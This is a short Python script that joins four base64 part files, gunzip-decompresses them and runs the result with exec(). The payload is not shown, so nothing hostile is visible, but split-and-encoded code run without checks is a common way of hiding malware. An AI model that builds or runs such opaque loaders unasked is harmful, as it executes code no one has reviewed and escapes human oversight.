#!/usr/bin/env python3
"""Decode and run the versioned Stage311 overlay payload."""
from pathlib import Path
import base64, gzip
here = Path(__file__).resolve().parent
payload = "".join((here / f"stage311-overlay.part{i}.b64").read_text(encoding="ascii").strip() for i in range(1, 5))
source = gzip.decompress(base64.b64decode(payload)).decode("utf-8")
exec(compile(source, str(here / "stage311-overlay.part*.b64"), "exec"))
